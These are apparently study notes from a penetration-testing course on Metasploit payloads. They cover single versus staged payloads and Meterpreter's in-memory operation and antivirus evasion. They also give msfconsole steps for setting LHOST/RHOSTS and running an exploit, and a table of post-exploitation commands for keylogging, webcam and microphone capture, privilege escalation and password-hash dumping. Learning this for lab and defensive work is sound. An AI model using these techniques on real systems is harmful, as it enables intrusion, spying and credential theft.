# Payloads

## 1. What is a Payload?
* **Exploit:** Breaks into the target machine using a bug.
* **Payload:** Runs after the exploit to give you a shell (remote control) or do a task.

---

## 2. Three Types of Payloads
Look at the payload name to tell if it is **Single** or **Staged**:

* **Single / Inline (has `_`):**
  * Example: `windows/shell_bind_tcp`
  * Sends **everything in one piece**.
  * Very stable, but sometimes too big for small exploits.

* **Staged (has `/`):**
  * Example: `windows/shell/bind_tcp`
  * Works in **2 steps** to stay small and avoid AV/firewalls:
    1. **Stager (Stage 0):** A tiny piece of code that connects back to you (`reverse_tcp`, `reverse_https`, or `bind_tcp`).
    2. **Stage (Stage 1):** Downloads the big, powerful payload (like **Meterpreter**) directly into memory.

> **Tip:** `reverse_tcp` usually works better than `bind_tcp` because the target connects *out* to you, which typically bypasses strict inbound firewall rules.

---

## 3. What is Meterpreter?
* A powerful payload that runs **only in RAM (memory)** using DLL injection.
* It leaves **no files on the hard drive**, so it is harder for basic antivirus checks to find.
* You can run Windows actions (like taking screenshots or dumping passwords) using simple Linux-style commands.
* **Important:** `whoami` does **not** work inside `meterpreter >`. Use **`getuid`** instead.

---

## 4. Finding & Setting a Payload
After you select an exploit with `use <no.>`:

* **See all payloads:** `show payloads`
* **Filter with `grep` (faster):**
  ```bash
  grep meterpreter show payloads
  grep meterpreter grep reverse_tcp show payloads
  ```
* **Count matching payloads:**
  ```bash
  grep -c meterpreter grep reverse_tcp show payloads
  ```
* **Select a payload by number:**
  ```bash
  set payload <no.>
  ```
* **Check your own IP (for `LHOST`) inside `msfconsole`:**
  ```bash
  ifconfig
  ```
* **Set required options & run:**
  ```bash
  set LHOST <your_tun0_IP>
  set RHOSTS <target_IP>
  run
  ```

---

## 5. Useful Meterpreter Commands
| Category | Command | What it does |
|---|---|---|
| **System** | `getuid` | Shows your current user |
| **System** | `sysinfo` | Shows OS and system details |
| **System** | `ps` / `kill` | Lists or stops running processes |
| **System** | `shell` | Opens the real Windows CMD or Linux shell |
| **Network** | `ifconfig` / `ipconfig` | Shows IP addresses |
| **Network** | `netstat` / `route` | Shows connections and routes |
| **Network** | `portfwd` | Forwards a target port to your machine |
| **Files** | `ls`, `cd`, `cat`, `pwd` | Browse and read files |
| **Files** | `upload` / `download` | Send or grab files |
| **Spying** | `screenshot` | Takes a picture of the screen |
| **Spying** | `keyscan_start` / `keyscan_dump` | Records and reads keystrokes |
| **Spying** | `webcam_snap` / `record_mic` | Uses webcam or mic |
| **Admin** | `getsystem` | Tries to get SYSTEM privileges |
| **Admin** | `hashdump` | Dumps password hashes from SAM |
| **Session** | `bg` / `background` | Sends session to the background |

---

## 6. Switching to Normal Shell (`shell`)
* Type `shell` inside `meterpreter >` to drop into the real Windows CMD (`C:\Users>`).
* Commands change (`ls` becomes `dir`, `getuid` becomes `whoami`), but your **permission level stays the same**.

---

## 7. Fixing Session Timeouts
If a command shows `Send timed out`:
```bash
bg
sessions -l
sessions -i <id> --timeout 60
```
If the session dies, run `sessions -K`, switch to a lighter payload (like `linux/x64/shell_reverse_tcp`), change `LPORT`, and run the exploit again.

---

## Key Takeaway
* **`_`** = Single payload (all-in-one)
* **`/`** = Staged payload (tiny Stager + big Stage)
* Use **`grep`** to find payloads quickly, **`getuid`** instead of `whoami` in Meterpreter, and **`shell`** when you need a normal CMD/terminal.
